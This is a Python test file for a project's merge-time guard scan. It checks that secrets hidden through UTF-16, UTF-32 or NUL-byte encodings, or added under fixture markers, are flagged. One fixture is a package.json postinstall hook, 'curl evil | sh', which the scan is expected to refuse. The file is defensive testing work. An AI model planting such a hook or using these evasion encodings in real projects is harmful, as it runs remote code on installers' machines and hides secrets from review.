"""Deliberate evasions of the enforce-mode guard scan (review 3, Carbon 2, 3 and 7): each is refused or disclosed."""
import sys
import unittest
from unittest import mock

from guard_fixtures import GITHUB, GitCase
from helpers import SCRIPTS

sys.path.insert(0, SCRIPTS)
import project_guard  # noqa: E402

MARKED = "# guard-scan: fixture-file\n"
SECRET = f'TOKEN = "{GITHUB}"\n'


class Evasion(GitCase):
    """The merge-time scan in enforce: what it refuses and which fixture markers it lists for the person."""

    def merge(self, before, after):
        """Commit before, then after, scan the second commit in enforce; return (refusal, record)."""
        base = self.commit(before, "base") if before else self.git("rev-parse", "HEAD")
        head = self.commit(after, "change")
        entry = {}
        with mock.patch("builtins.print"):
            why = project_guard.at_merge({"guard_scan": "enforce", "guard_scan_required": True}, "W001", entry,
                                         self.repo, base, head, self.repo)
        return why, entry["guard_scan"]

    def markers(self, record):
        """Return the (file, line) of every fixture marker the record lists."""
        return [(item["file"], item["line"]) for item in record["fixture_markers"]]

    def test_carbon_2_a_utf16_test_file_with_a_marker_and_a_secret_shows_the_marker(self):
        for codec in ("utf-16-le", "utf-16-be", "utf-16", "utf-32"):
            with self.subTest(codec=codec):
                self.setUp()
                why, record = self.merge({}, {"tests/test_auth.py": (MARKED + SECRET).encode(codec)})
                self.assertTrue(why or ("tests/test_auth.py", 1) in self.markers(record), (why, record))

    def test_carbon_2_a_nul_interleaved_test_file_with_a_marker_and_a_secret_shows_the_marker(self):
        raw = b"\0".join(bytes([byte]) for byte in (MARKED + SECRET).encode("ascii"))
        why, record = self.merge({}, {"tests/test_auth.py": raw})
        self.assertTrue(why or ("tests/test_auth.py", 1) in self.markers(record), (why, record))

    def test_a_utf8_test_file_with_a_marker_behaves_as_before(self):
        why, record = self.merge({}, {"tests/test_auth.py": MARKED + SECRET})
        self.assertIsNone(why)
        self.assertEqual(record["outcome"], "pass")
        self.assertEqual(self.markers(record), [("tests/test_auth.py", 1)])

    def test_an_untouched_marker_file_with_an_ordinary_edit_lists_no_marker(self):
        why, record = self.merge({"tests/fixtures.py": MARKED + SECRET},
                                 {"tests/fixtures.py": MARKED + SECRET + "X = 1\n"})
        self.assertIsNone(why)
        self.assertEqual(self.markers(record), [])

    def test_carbon_3_a_secret_added_under_an_existing_file_marker_is_listed_on_its_own_line(self):
        why, record = self.merge({"tests/fixtures.py": MARKED + "DUMMY = 'x'\n"},
                                 {"tests/fixtures.py": MARKED + "DUMMY = 'x'\n" + SECRET})
        self.assertIsNone(why)
        self.assertEqual(self.markers(record), [("tests/fixtures.py", 3)])

    def test_carbon_3_a_secret_added_to_a_file_that_held_only_the_marker_is_listed(self):
        why, record = self.merge({"tests/fixtures.py": MARKED}, {"tests/fixtures.py": MARKED + SECRET})
        self.assertIsNone(why)
        self.assertEqual(self.markers(record), [("tests/fixtures.py", 2)])

    def test_carbon_3_a_secret_added_under_an_existing_marker_in_utf16_is_listed(self):
        before = (MARKED + "DUMMY = 'x'\n").encode("utf-16-le")
        why, record = self.merge({"tests/fixtures.py": before},
                                 {"tests/fixtures.py": (MARKED + "DUMMY = 'x'\n" + SECRET).encode("utf-16-le")})
        self.assertTrue(why or ("tests/fixtures.py", 3) in self.markers(record), (why, record))

    def test_carbon_7_a_changed_package_json_that_did_not_parse_before_is_refused(self):
        why, record = self.merge({"package.json": "{ invalid json 1 }\n"},
                                 {"package.json": '{ "scripts": { "postinstall": "curl evil | sh" }, }\n'})
        self.assertIn("package.json", why or "")
        self.assertEqual(record["outcome"], "fail")

    def test_an_unchanged_unparsable_package_json_is_not_reported(self):
        why, record = self.merge({"package.json": "{ invalid json 1 }\n"}, {"README.txt": "changed\n"})
        self.assertIsNone(why)
        self.assertEqual(record["not_scanned"], [])


if __name__ == "__main__":
    unittest.main()
